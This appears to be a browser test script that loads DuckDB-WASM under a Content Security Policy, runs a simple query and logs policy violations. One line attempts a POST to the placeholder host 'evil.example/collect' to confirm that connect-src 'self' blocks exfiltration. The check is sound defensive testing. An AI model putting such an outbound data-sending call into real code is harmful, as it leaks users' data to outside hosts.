// External module only (no inline script), same-origin worker and wasm: what a Vite build ships.
import * as duckdb from '/node_modules/@duckdb/duckdb-wasm/dist/duckdb-browser.mjs';
const B = '/node_modules/@duckdb/duckdb-wasm/dist/';
const out = document.getElementById('out');
window.cspViolations = [];
document.addEventListener('securitypolicyviolation', (e) => window.cspViolations.push(`${e.effectiveDirective} ${e.blockedURI}`));
try {
  const db = new duckdb.AsyncDuckDB(new duckdb.VoidLogger(), new Worker(B + 'duckdb-browser-mvp.worker.js'));
  await Promise.race([
    db.instantiate(B + 'duckdb-mvp.wasm'),
    new Promise((_, rej) => setTimeout(() => rej(new Error('instantiate timeout')), 20000)),
  ]);
  const c = await db.connect();
  const r = await c.query('SELECT 40 + 2 AS answer');
  window.result = { ok: true, answer: Number(r.toArray()[0].answer) };
  // an exfiltration attempt must be blocked by connect-src 'self'
  window.result.exfil = await fetch('https://evil.example/collect', { method: 'POST', body: 'x' }).then(() => 'sent', (e) => 'blocked');
} catch (e) {
  window.result = { ok: false, error: String(e).slice(0, 200) };
}
out.textContent = JSON.stringify(window.result);
